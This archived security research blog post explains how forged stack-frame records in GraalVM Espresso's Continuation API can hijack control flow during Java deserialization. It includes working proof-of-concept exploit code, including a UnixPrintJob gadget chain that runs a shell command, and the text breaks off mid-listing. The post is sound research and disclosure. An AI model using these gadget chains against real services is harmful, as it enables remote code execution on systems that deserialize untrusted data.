---
title: 'Hacking GraalVM Espresso: Abusing Continuation API to Make ROP-Like Attack'
author: X1r0z
blog_name: X1r0z Blog
blog_url: https://exp10it.io/
source_url: https://exp10it.io/posts/hacking-graalvm-espresso-abusing-continuation-api-to-make-rop-like-attack
published_at: '2025-08-23'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- Java
- GraalVM
- Deserialization
- ROP
summary: 'Hacking GraalVM Espresso: Abusing Continuation API to Make ROP-Like Attack'
license: 版权归原作者所有
content_hash: sha256:eb15810ba01cf4f77af9688f97131a19349eed58c5e7463133ed72618931ff60
---

> **原文标题**：Hacking GraalVM Espresso: Abusing Continuation API to Make ROP-Like Attack
> **作者 / 博客**：X1r0z（[X1r0z Blog](https://exp10it.io/)）
> **原文链接**：<https://exp10it.io/posts/hacking-graalvm-espresso-abusing-continuation-api-to-make-rop-like-attack>
> **发布日期**：2025-08-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

My presentation at GEEKCON 2025 has been made public. The slide is available on the following links:

- <http://geekcon.top>
- <https://github.com/X1r0z/presentations>

## Table of contents

Open Table of contents

- [Introduction](#introduction)
- [What is GraalVM Espresso?](#what-is-graalvm-espresso)
- [Dive into Continuation API](#dive-into-continuation-api)
- [Abusing Continuation API](#abusing-continuation-api)
  - [Jumping in different methods](#jumping-in-different-methods)
  - [UnixPrintJob RCE Gadget](#unixprintjob-rce-gadget)
  - [True JDK-Only RCE Gadget](#true-jdk-only-rce-gadget)
  - [Constructing Gadget through Generator](#constructing-gadget-through-generator)
- [Conclusion](#conclusion)

## Introduction

Deserialization vulnerabilities have always been among the most severe vulnerabilities in Java applications. The core principle is that attackers can construct a specific deserialization chain, which is called a “gadget”, to cause a Java application to trigger specific malicious logic when calling the `ObjectInputStream.readObject` method, such as calling `Runtime.exec` to execute a command or using the `defineClass` method in `TemplatesImpl` to load malicious bytecode.

Finding gadgets is the most challenging part of exploiting Java deserialization vulnerabilities. The earliest deserialization exploit tool came from [ysoserial](https://github.com/frohoff/ysoserial) written by Chris Frohoff. However, most deserialization gadgets currently rely on specific third-party dependencies, such as `commons-collections`, `commons-beanutils`, or the Spring Framework. Aside from the early gadgets JDK7u21 and JDK8u20, there are almost no other gadgets that only rely on the JDK itself.

Last year, I stumbled upon the GraalVM Espresso JDK distribution. Its GitHub repository contains an introduction to the Continuation API.

<https://github.com/oracle/graal/blob/master/espresso/docs/continuations.md>

One of the sections caught my eye:

> Deserializing a continuation supplied by an attacker will allow a complete takeover of the JVM. Only resume continuations you persist yourself!

This piqued my curiosity, and I decided to spend some time researching this interesting feature.

Ultimately, I developed a Java deserialization gadget that only relies on the Espresso JDK itself. This gadget works on all Espresso JDKs that support the Continuation API (currently, the latest version is also exploitable). Because the construction of this gadget is very similar to the ROP (Return Oriented Programming) attack used in binary exploitation, I call it ROP-like Deserialization.

However, triggering this gadget requires a specific method call, which is `Continuation.resume` method, so it’s not perfect, but I’m still happy to share this technique in this article.

All the code in this article is available on GitHub: <https://github.com/X1r0z/hacking-espresso>

## What is GraalVM Espresso?

As we all know, the JDK includes many different distributions, such as Oracle JDK, Open JDK, Azul JDK, and Eclipse Temurin JDK. GraalVM, maintained by Oracle, is one of these distributions.

One of GraalVM’s most well-known features is its Native Image feature, which allows Java programs to be packaged into native binary executable files, such as EXE, ELF and Mach-O, through AOT (Ahead of Time) compilation. These binaries can run without a JVM and have extremely fast startup times and lower memory usage.

Espresso is GraalVM’s implementation of the JVM specification, written in Java and running on the Truffle framework.

<https://www.graalvm.org/latest/reference-manual/espresso/>

<https://github.com/oracle/graal/blob/master/espresso/README.md>

Spending considerable time and space on a detailed introduction to the Espresso JDK is clearly beyond the scope of this article. For now, you can simply think of it as a JVM similar to HotSpot.

## Dive into Continuation API

The Espresso JDK provides a Continuation API for saving and restoring the call stack during program execution.

<https://github.com/oracle/graal/blob/master/espresso/docs/continuations.md>

<https://github.com/oracle/graal/blob/master/espresso/docs/serialization.md>

<https://github.com/oracle/graal/blob/master/espresso/docs/generators.md>

According to the documentation, there are two ways to use the Continuation API: `ContinuationEntryPoint` and `Generator`, corresponding to the low-level and high-level approaches, respectively.

Take `ContinuationEntryPoint` as an example:

```java
package exploit;

import org.graalvm.continuations.ContinuationEntryPoint;
import org.graalvm.continuations.SuspendCapability;

import java.io.Serializable;

public class Job implements ContinuationEntryPoint, Serializable {
    @Override
    public void start(SuspendCapability suspendCapability) {
        System.out.println("Continuation started");
        suspendCapability.suspend();
        System.out.println("Continuation ended");
    }
}
```

```java
package exploit;

import org.graalvm.continuations.Continuation;
import util.SerializeUtil;

public class Demo {
    public static void main(String[] args) throws Throwable {
        // init classes
        Job job = new Job();
        Continuation continuation = Continuation.create(job);

        // resume continuation
        continuation.resume();

        // serialize and deserialize continuation
        System.out.println("serialize and deserialize");
        byte[] data = SerializeUtil.serialize(continuation);
        Continuation deserialized = (Continuation) SerializeUtil.deserialize(data);

        // resume the persistent continuation
        deserialized.resume();
    }
}
```

Note that the Continuation API is a built-in JDK feature, but when compiling Java code, you need to add the corresponding dependency in pom.xml

<https://mvnrepository.com/artifact/org.graalvm.espresso/continuations>

```xml
<dependency>
    <groupId>org.graalvm.espresso</groupId>
    <artifactId>continuations</artifactId>
    <version>24.1.1</version>
    <scope>compile</scope>
</dependency>
```

At runtime, you need to add the following JVM parameters

```bash
--experimental-options --java.Continuum=true
```

Now let’s get back on track, running the above code will output the following:

```bash
Continuation started
serialize and deserialize
Continuation ended
```

When the `Continuation.resume` method is called for the first time, Espresso saves the execution progress of the Job object (by calling the `SuspendCapability.suspend` method). The continuation object can then be serialized and saved in memory or on disk.

When deserializing, developers can resume the execution of the Job by calling the `Continuation.resume` method, that is, the Job will start executing after the `SuspendCapability.suspend` method.

We say that Java deserialization saves and restores the state of an object. Here, we say that the Continuation API can save and restore the execution process of a method in an object. That is, we can set a checkpoint by calling the `SuspendCapability.suspend` method to “pause” the method during execution, and save and restore the checkpoint through the serialization and deserialization process. After that, the program can continue running from the checkpoint where it was paused.

Espresso’s Continuation API is undoubtedly a powerful feature for Java programs, so let’s take a look at how it works.

`org.graalvm.continuations.Continuation` is an interface, and its implementation is located in `org.graalvm.continuations.ContinuationImpl`.

The following Javadoc for the ContinuationImpl class describes how the JVM call stack changes during suspend and resume.

```java
/**
 * Implementation of the {@link Continuation} class.
 *
 * <h1>Suspend</h1>
 *
 * <p>
 * The stack of a resume/suspend cycle has this form:
 *
 * <h2>Suspend</h2>
 *
 * <pre>
 *     .                                .
 *     .                                .
 *     +--------------------------------+
 *     |                                |
 *     |    ContinuationImpl.resume()   |
 *     |                                |
 *     +--------------------------------+
 *     |                                |
 *     |    ContinuationImpl.start0()   | <-- For the first resume
 *     |            OR                  |
 *     |    ContinuationImpl.resume0()  | <-- For continuations that have been suspended at least once before.
 *     |                                |
 *     |================================|
 *     |                                |
 *     |    VM code                     |
 *     |                                |
 *     |================================| <--+
 *     |                                |    |
 *     |    ContinuationImpl.run()      |    |
 *     |                                |    |
 *     |--------------------------------|    |
 *     |    EntryPoint.start()          |    |
 *     |--------------------------------|    |
 *     |    Java Frame                  |    |
 *     |--------------------------------|    |
 *     |    Java Frame                  |    |
 *     +--------------------------------+    |
 *     .                                .    |
 *     .        ...                     .     \\__ Continuation frames to be recorded
 *     .                                .     /
 *     +--------------------------------+    |
 *     |    Java Frame                  |    |
 *     |--------------------------------|    |
 *     |                                |    |
 *     |    ContinuationImpl.suspend()  |    |
 *     |                                |    |
 *     |--------------------------------| <--+
 *     |                                |
 *     |    ContinuationImpl.suspend0() |
 *     |                                |
 *     |================================|
 *     |                                |
 *     |    VM Code                     |
 *     |                                |
 *     +--------------------------------+
 * </pre>
 *
 * <p>
 * Recorded frame may not:
 * <ul>
 * <li>Be Non-Java frames (in particular, no native method), except for
 * {@link ContinuationImpl#resume0()} / {@link ContinuationImpl#start0()} and
 * {@link ContinuationImpl#suspend0()}.</li>
 * <li>Hold any lock (neither a monitor, nor any kind of standard lock from
 * {@link java.util.concurrent}).</li>
 * </ul>
 *
 * After suspension, the stack will be the following, and so without any java-side observable frame
 * popping or bytecode execution:
 *
 * <pre>
 *     .                               .
 *     .                               .
 *     +-------------------------------+
 *     |                               |
 *     |    ContinuationImpl.resume()  |
 *     |                               |
 *     +-------------------------------+
 * </pre>
 *
 * Control is then returned to the caller.
 *
 * <h2>Resume</h2>
 *
 * Resuming takes a stack of the form
 *
 * <pre>
 *     .                                .
 *     .                                .
 *     +--------------------------------+
 *     |                                |
 *     |    ContinuationImpl.resume()   |
 *     |                                |
 *     +--------------------------------+
 *     |                                |
 *     |    ContinuationImpl.resume0()  |
 *     |                                |
 *     |================================|
 *     |                                |
 *     |    VM code                     |
 *     |                                |
 *     +================================+
 * </pre>
 *
 * Back to
 *
 * <pre>
 *     .                                .
 *     .                                .
 *     +--------------------------------+
 *     |                                |
 *     |    ContinuationImpl.resume()   |
 *     |                                |
 *     +--------------------------------+
 *     |                                |
 *     |    ContinuationImpl.resume0()  |
 *     |                                |
 *     |================================|
 *     |                                |
 *     |    VM code                     |
 *     |                                |
 *     |================================| <--+
 *     |                                |    |
 *     |    ContinuationImpl.run()      |    |
 *     |                                |    |
 *     |--------------------------------|    |
 *     |    EntryPoint.start()          |    |
 *     |--------------------------------|    |
 *     |    Java Frame                  |    |
 *     |--------------------------------|    |
 *     |    Java Frame                  |    |
 *     +--------------------------------+    |
 *     .                                .    |
 *     .        ...                     .     \\__ Recorded frames
 *     .                                .     /
 *     +--------------------------------+    |
 *     |    Java Frame                  |    |
 *     |--------------------------------|    |
 *     |                                |    |
 *     |    ContinuationImpl.suspend()  |    |
 *     |                                |    |
 *     +--------------------------------+ <--+
 * </pre>
 *
 * Then, control is handed back to {@link #suspend()}, which can then continue and complete
 * normally, effectively allowing to resume execution in the caller of {@link #suspend()}
 *
 * <h1>Record</h1>
 *
 * <p>
 * The recorded Java Frames are handled internally by the VM, and only exposed to the Java world
 * when {@link #ensureMaterialized()} is called, at which point a {@link FrameRecord Java
 * representation} of the stack record is stored in {@link #stackFrameHead}, and the VM may discard
 * its own internal record.
 *
 * <p>
 * This Java record can then be used to serialize the continuation. Note that the contents of the
 * Java record is VM-dependent, and no assumptions should be made of its contents.
 *
 * <p>
 * The Java record can be brought back to the VM internals through {@link #ensureDematerialized()}.
 * Sanity checks may be performed to ensure the VM can recover from these frames.
 */
```

When calling `SuspendCapability.suspend`, it will enter `org.graalvm.continuations.ContinuationImpl#trySuspend` method

![image-20250822215321093](./images/01.webp)

Finally, the `suspend0` native method is called, which mainly does some checks.

<https://github.com/oracle/graal/blob/47d997e14c7581136fe01e68dda0f606a7941fde/espresso/src/com.oracle.truffle.espresso/src/com/oracle/truffle/espresso/substitutions/Target_org_graalvm_continuations_ContinuationImpl.java#L49>

The Continuation then needs to be serialized, so `org.graalvm.continuations.ContinuationImpl#writeObjectExternal` method is called

![image-20250822215428530](./images/02.webp)

The `ensureMaterialized` method calls the `materialize0` native method and saves the current call stack to the `stackFrameHead` list, which is a linked list

During deserialization, `org.graalvm.continuations.ContinuationImpl#readObjectExternalImpl` is called to restore the relevant fields

![image-20250822215611314](./images/03.webp)

`org.graalvm.continuations.ContinuationImpl#resume` will be called when resuming

![image-20250822215705805](./images/04.webp)

The `ensureDematerialized` method calls the `dematerialize0` native method and restores the JVM call stack according to the contents of the stackFrameHead list.

<https://github.com/oracle/graal/blob/47d997e14c7581136fe01e68dda0f606a7941fde/espresso/src/com.oracle.truffle.espresso/src/com/oracle/truffle/espresso/substitutions/Target_org_graalvm_continuations_ContinuationImpl.java#L182>

Here we focus on the stackFrameHead field, which is essentially a linked list implemented by the `org.graalvm.continuations.ContinuationImpl.FrameRecord` structure.

![image-20250822215815368](./images/05.webp)

![image-20250822215822958](./images/06.webp)

A `FrameRecord` represents a stack frame and records the following information:

- `next`: Points to the next `FrameRecord` (single-linked list structure)
- `primitives` and `pointers`: Stacks of primitive and reference types and the local variable table (each storage unit is called a `slot`)
- `method`: The method called currently
- `bci`: bytecode index, the offset of the currently executed opcode in the bytecode (similar in function to the EIP/RIP registers)

We can call the `toDebugString` method before resume to observe the contents of `stackFrameHead`

```java
package exploit;

import org.graalvm.continuations.Continuation;
import util.SerializeUtil;

public class Demo {
    public static void main(String[] args) throws Throwable {
        // init classes
        Job job = new Job();
        Continuation continuation = Continuation.create(job);

        // resume continuation
        continuation.resume();

        // serialize and deserialize continuation
        System.out.println("serialize and deserialize");
        byte[] data = SerializeUtil.serialize(continuation);
        Continuation deserialized = (Continuation) SerializeUtil.deserialize(data);

        // resume the persistent continuation
        System.out.println(deserialized.toDebugString());
        // deserialized.resume();
    }
}
```

Output:

```bash
Continuation[SUSPENDED] with recorded frames:
  org.graalvm.continuations.ContinuationImpl.suspend(ContinuationImpl.java:821)
    Current bytecode index: 1
    Pointers: [this continuation, null]
    Primitives: 0, 0
  org.graalvm.continuations.ContinuationImpl.trySuspend(ContinuationImpl.java:479)
    Current bytecode index: 44
    Pointers: [this continuation, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0
  org.graalvm.continuations.SuspendCapability.suspend(SuspendCapability.java:72)
    Current bytecode index: 4
    Pointers: [org.graalvm.continuations.SuspendCapability@736e2512, null]
    Primitives: 0, 0
  app//exploit.Job.start(Job.java:12)
    Current bytecode index: 9
    Pointers: [exploit.Job@b2cb001, org.graalvm.continuations.SuspendCapability@736e2512, null, null]
    Primitives: 0, 0, 0, 0
  org.graalvm.continuations.ContinuationImpl.run(ContinuationImpl.java:697)
    Current bytecode index: 38
    Pointers: [this continuation, org.graalvm.continuations.SuspendCapability@736e2512, null, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0
```

The `bci` offset of the Job.start method is 9, which corresponds exactly to the `invokevirtual` bytecode, where the suspend method is called.

*The `bci` offset can be viewed using the `jclasslib` plugin in IntelliJ IDEA or the `javap -c -s -p -l <className>` command.*

![image-20250822220431275](./images/07.webp)

This means that `bci` points to an opcode that has already executed. Therefore, when resuming, execution will begin at the opcode after `bci`.

Also, note that the opcode pointed to by `bci` can only be `invokestatic`, `invokespecial`, `invokeinterface`, or `invokevirtual`, and `invokedynamic` is not included. This can be seen in the Espresso source code:

<https://github.com/oracle/graal/blob/dafeca6d4db8f45b20496e193f8e926db27423f7/espresso/src/com.oracle.truffle.espresso/src/com/oracle/truffle/espresso/vm/continuation/HostFrameRecord.java#L134>

The above is the core principle of the Continuation API: using the `stackFrameHead` linked list to store the call stack of an object. Then, during deserialization, by parsing the `stackFrameHead` structure, the execution process of the method can be resumed and continued.

## Abusing Continuation API

So, what’s the vulnerability here? If you’ve read the analysis above and have some basic knowledge of binary exploitation, you might be familiar with a technique called SROP (Sigreturn-oriented programming).

> <https://en.wikipedia.org/wiki/Sigreturn-oriented_programming>

In SROP, an attacker can forge a `sigcontext` structure on the stack based on an existing vulnerability, and use the `sigreturn` syscall to restore register values (including EIP/RIP) using `sigcontext`. In this way, the attacker can modify the control flow when restoring registers and finally get a shell.

![Process of Signal Handlering](./images/08.webp)

Based on the above knowledge, you will find that the principle of `stackFrameHead` is similar to `sigcontext`. We can also control the structure of the `stackFrameHead` linked list, thereby modifying the JVM call stack during the resume, and then hijacking the control flow to achieve a ROP-like attack.

So, this is the core of abusing the Continuation API to achieve RCE. When modifying the `stackFrameHead` structure, we focus on the `next`, `method`, `pointers`, `primitives` and `bci` fields. Depending on the modified fields, we can get the following different effects:

- modify `bci` only: Jump to a specific opcode within the current method
- modify `bci` and `method`: Jump to a specific opcode within a specific method (similar to the concept of “gadgets” in Pwn)
- modify `next`: Forge the calling relationships between multiple methods, hijack the control flow, and implement “ROP” attacks
- modify `pointers` and `primitives`: Modify the local variable table to control the parameters passed to the method call or the return value of the return statement

Similar to the concept of gadgets (assembly instruction fragments) in ROP, “gadgets” here refer to JVM opcodes (specified by `method` and `bci`).

We need to find a gadget (actually, a `method` and `bci`) within the Espresso JDK itself and third-party dependencies that can implement malicious logic (such as command execution). It must meet the following conditions:

1. The method must contain multiple method calls. In other words, it must contain the `invokestatic/invokespecial/invokeinterface/invokevirtual` opcode (excluding `invokedynamic`). This is because `bci` can only point to the `invoke*` opcode and will continue execution from the point after that opcode.
2. The method must be static. Otherwise, the object containing the method must be serializable, or the subsequent JVM opcodes to be executed (the opcodes after `bci`) must not access the `this` pointer.

### Jumping in different methods

Let’s start with the easy part: modifying `next` and `bci` to redirect the program to some other method.

Consider the following `Job` class, which implements the `ContinuationEntryPoint` interface

```java
package exploit;

import org.graalvm.continuations.ContinuationEntryPoint;
import org.graalvm.continuations.SuspendCapability;

import java.io.Serializable;

public class Job implements ContinuationEntryPoint, Serializable {
    @Override
    public void start(SuspendCapability suspendCapability) {
        System.out.println("Continuation started");
        suspendCapability.suspend();
        System.out.println("Continuation ended");
    }
}
```

In addition, we have a `Util` class whose exec method passes parameters to `Runtime.exec` method to execute the command

```java
package exploit;

public class Util {
    public static void exec(String command) throws Exception {
        System.out.println("executing command: " + command);
        Runtime.getRuntime().exec(command);
    }
}
```

We can call `toDebugString` to view the current `stackFrameHead` structure

```java
package exploit;

import org.graalvm.continuations.Continuation;
import util.SerializeUtil;

public class Example {
    public static void main(String[] args) throws Throwable {
        // init classes
        Job job = new Job();
        Continuation continuation = Continuation.create(job);

        // resume continuation
        continuation.resume();

        // serialize and deserialize continuation
        System.out.println("serialize and deserialize");
        byte[] data = SerializeUtil.serialize(continuation);
        Continuation deserialized = (Continuation) SerializeUtil.deserialize(data);

        // resume the persistent continuation
        System.out.println(deserialized.toDebugString());
        deserialized.resume();
    }
}
```

Output:

```java
Continuation[SUSPENDED] with recorded frames:
  org.graalvm.continuations.ContinuationImpl.suspend(ContinuationImpl.java:821)
    Current bytecode index: 1
    Pointers: [this continuation, null]
    Primitives: 0, 0
  org.graalvm.continuations.ContinuationImpl.trySuspend(ContinuationImpl.java:479)
    Current bytecode index: 44
    Pointers: [this continuation, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0
  org.graalvm.continuations.SuspendCapability.suspend(SuspendCapability.java:72)
    Current bytecode index: 4
    Pointers: [org.graalvm.continuations.SuspendCapability@117f2070, null]
    Primitives: 0, 0
  app//exploit.Job.start(Job.java:12)
    Current bytecode index: 9
    Pointers: [exploit.Job@3a48073f, org.graalvm.continuations.SuspendCapability@117f2070, null, null]
    Primitives: 0, 0, 0, 0
  org.graalvm.continuations.ContinuationImpl.run(ContinuationImpl.java:697)
    Current bytecode index: 38
    Pointers: [this continuation, org.graalvm.continuations.SuspendCapability@117f2070, null, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0
```

`stackFrameHead` itself is a linked list, the first element of which points to the `org.graalvm.continuations.ContinuationImpl.run` method at the bottom.

When restoring the call stack, methods are executed from top to bottom. Here, we can try to modify the stack frame above `Job.start` to call the `Util.exec` method.

Now that we’ve determined the `method` is `Util.exec`, we need to determine the specific value of `bci`.

The bytecode for `Util.exec` is as follows:

```java
 0 getstatic #7 <java/lang/System.out : Ljava/io/PrintStream;>
 3 aload_0
 4 invokedynamic #13 <makeConcatWithConstants, BootstrapMethods #0>
 9 invokevirtual #17 <java/io/PrintStream.println : (Ljava/lang/String;)V>
12 invokestatic #23 <java/lang/Runtime.getRuntime : ()Ljava/lang/Runtime;>
15 aload_0
16 invokevirtual #29 <java/lang/Runtime.exec : (Ljava/lang/String;)Ljava/lang/Process;>
19 pop
20 return
```

Here we can see some `invoke*` opcodes. At `bci = 9`, there is an `invokevirtual` call. After that, there is a call to `Runtime.exec`. Obviously, we can set the value of `bci` to 9.

Therefore, the final payload is as follows:

```java
package exploit.gadget;

import exploit.Job;
import exploit.Util;
import util.ReflectUtil;
import util.SerializeUtil;
import org.graalvm.continuations.Continuation;

import java.lang.reflect.Method;

public class JumpInMethods {
    public static void main(String[] args) throws Exception {
        Job job = new Job();

        Continuation continuation = Continuation.create(job);
        continuation.resume();

        byte[] serialized = SerializeUtil.serialize(continuation);
        System.out.println("serialized");

        Continuation deserialized = (Continuation) SerializeUtil.deserialize(serialized);
        System.out.println("deserialized");

        // org.graalvm.continuations.ContinuationImpl.run
        Object stackFrameHead = ReflectUtil.getFieldValue(deserialized, "stackFrameHead");
        Object next = stackFrameHead;

        // exploit.Job.start
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.SuspendCapability.suspend
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.ContinuationImpl.trySuspend
        next = ReflectUtil.getFieldValue(next, "next");

        Method method = Util.class.getDeclaredMethod("exec", String.class);
        Object[] pointers = new Object[]{ null, "open -a Calculator" };
        long[] primitives = new long[]{ 0, 0 };
        int bci = 9;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        System.out.println(deserialized.toDebugString());
        deserialized.resume();
    }
}
```

After executing the code, the command is successfully executed

![image-20250822233434046](./images/09.webp)

At this time, the `stackFrameHead` is as follows:

```java
Continuation[SUSPENDED] with recorded frames:
  org.graalvm.continuations.ContinuationImpl.suspend(ContinuationImpl.java:821)
    Current bytecode index: 1
    Pointers: [this continuation, null]
    Primitives: 0, 0
  app//exploit.Util.exec(Util.java:5)
    Current bytecode index: 9
    Pointers: [open -a Calculator]
    Primitives: 0
  org.graalvm.continuations.SuspendCapability.suspend(SuspendCapability.java:72)
    Current bytecode index: 4
    Pointers: [org.graalvm.continuations.SuspendCapability@57f64f41, null]
    Primitives: 0, 0
  app//exploit.Job.start(Job.java:12)
    Current bytecode index: 9
    Pointers: [exploit.Job@7ec7903b, org.graalvm.continuations.SuspendCapability@57f64f41, null, null]
    Primitives: 0, 0, 0, 0
  org.graalvm.continuations.ContinuationImpl.run(ContinuationImpl.java:697)
    Current bytecode index: 38
    Pointers: [this continuation, org.graalvm.continuations.SuspendCapability@57f64f41, null, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0
```

### UnixPrintJob RCE Gadget

In real-world scenarios, gadgets like `Util.exec` are rarely found, so we need to find other available gadgets.

Theoretically, there could be more than one gadget within the JDK and third-party dependencies, and more than one type of gadget (command execution/deserialization/arbitrary file read or write/SSRF).

Here’s a command execution gadget I found within the built-in Espresso JDK library: `sun.print.UnixPrintJob.PrinterSpooler#run`

There is a call to `Runtime.exec` inside the method

![image-20250823001126081](./images/10.webp)

There is a `Runtime.exec` call at position 102, so `bci` can be set to 98 (`invokevirtual` opcode)

![image-20250823001214009](./images/11.webp)

Theoretically, you can refer to the code in the previous section and achieve RCE by controlling `method`, `bci`, `pointers` and `primitives`. However, if you really try it, you will find that no matter how you control `pointers`, the parameter passed to `Runtime.exec` is always `null`.

So let’s review the bytecode of `sun.print.UnixPrintJob.PrinterSpooler#run` to see why:

```java
 98 invokevirtual #140 <sun/print/UnixPrintJob.printExecCmd : (Ljava/lang/String;Ljava/lang/String;ZLjava/lang/String;ILjava/lang/String;)[Ljava/lang/String;>
101 astore_2
102 invokestatic #144 <java/lang/Runtime.getRuntime : ()Ljava/lang/Runtime;>
```

Based on the previous content, we set `bci` to 98. At this point, the `astore_2` opcode will continue to execute, saving the top element of the operand stack to `pointers[2]`. However, the top of the operand stack is empty (null), causing `execCmd` variable corresponding to `idx = 2` in the local variable table to be null.

The solution is to find a gadget that executes the `areturn` opcode and saves the command string to be executed to the top of the stack.

Here I found `sun.print.UnixPrintJob#printExecCmd`

![image-20250823123558232](./images/12.webp)

The `invokevirtual` opcode is present at position 367, so we can set `bci` to 367, allowing the following `areturn` opcode to execute.

Next, we construct two adjacent stack frames: first, the `printExecCmd` method executes, using the `areturn` opcode to save the specified string to the top of the operand stack. Then, the `run` method executes, removing the element from the top of the stack and saving it to the `execCmd` variable, which is then passed to `Runtime.exec` to execute the command.

Long story short, our final payload is as follows:

```java
package exploit.gadget;

import exploit.Job;
import util.ReflectUtil;
import util.SerializeUtil;
import org.graalvm.continuations.Continuation;

import java.lang.reflect.Method;

public class ContinuationGadget {
    public static void main(String[] args) throws Exception {
        Job job = new Job();

        Continuation continuation = Continuation.create(job);
        continuation.resume();

        byte[] serialized = SerializeUtil.serialize(continuation);
        System.out.println("serialized");

        Continuation deserialized = (Continuation) SerializeUtil.deserialize(serialized);
        System.out.println("deserialized");

        // org.graalvm.continuations.ContinuationImpl.run
        Object stackFrameHead = ReflectUtil.getFieldValue(deserialized, "stackFrameHead");
        Object next = stackFrameHead;

        Method method;
        Object[] pointers;
        long[] primitives;
        int bci;

        // exploit.Job.start
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.SuspendCapability.suspend
        next = ReflectUtil.getFieldValue(next, "next");

        method = Class.forName("sun.print.UnixPrintJob$PrinterSpooler").getDeclaredMethod("run");
        pointers = new Object[]{ null, null, "a", "b", "c", "d", "e" };
        primitives = new long[]{  0, 0, 0, 0, 0, 0, 0 };
        bci = 98;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        // org.graalvm.continuations.ContinuationImpl.trySuspend
        next = ReflectUtil.getFieldValue(next, "next");

        method = Class.forName("sun.print.UnixPrintJob").getDeclaredMethod("printExecCmd", String.class, String.class, boolean.class, String.class, int.class, String.class);
        pointers = new Object[]{ null, null, "a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", new String[] { "/bin/sh", "-c", "open -a Calculator" } };
        primitives = new long[]{  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0 };
        bci = 367;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        System.out.println(deserialized.toDebugString());
        deserialized.resume();
    }
}
```

After executing the code, the command is successfully executed

![image-20250823124233293](./images/13.webp)

At this time, the `stackFrameHead` is as follows:

```bash
Continuation[SUSPENDED] with recorded frames:
  org.graalvm.continuations.ContinuationImpl.suspend(ContinuationImpl.java:821)
    Current bytecode index: 1
    Pointers: [this continuation, null]
    Primitives: 0, 0
  java.desktop/sun.print.UnixPrintJob.printExecCmd(UnixPrintJob.java:901)
    Current bytecode index: 367
    Pointers: [null, a, b, c, d, e, f, g, h, i, j, k, l, [Ljava.lang.String;@25af762a]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
  java.desktop/sun.print.UnixPrintJob$PrinterSpooler.run(UnixPrintJob.java:983)
    Current bytecode index: 98
    Pointers: [null, a, b, c, d, e]
    Primitives: 0, 0, 0, 0, 0, 0
  app//exploit.Job.start(Job.java:12)
    Current bytecode index: 9
    Pointers: [exploit.Job@28f12a0f, org.graalvm.continuations.SuspendCapability@42a86b92, null, null]
    Primitives: 0, 0, 0, 0
  org.graalvm.continuations.ContinuationImpl.run(ContinuationImpl.java:697)
    Current bytecode index: 38
    Pointers: [this continuation, org.graalvm.continuations.SuspendCapability@42a86b92, null, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0
```

### True JDK-Only RCE Gadget

Although we successfully used the `UnixPrintJob` class in the built-in JDK library to construct an RCE gadget in the previous section, when you deserialize this payload in a clean environment, an exception will be thrown.

```java
package exploit;

import org.graalvm.continuations.Continuation;
import util.SerializeUtil;

import java.util.Base64;

public class Test {
    public static void main(String[] args) throws Exception {
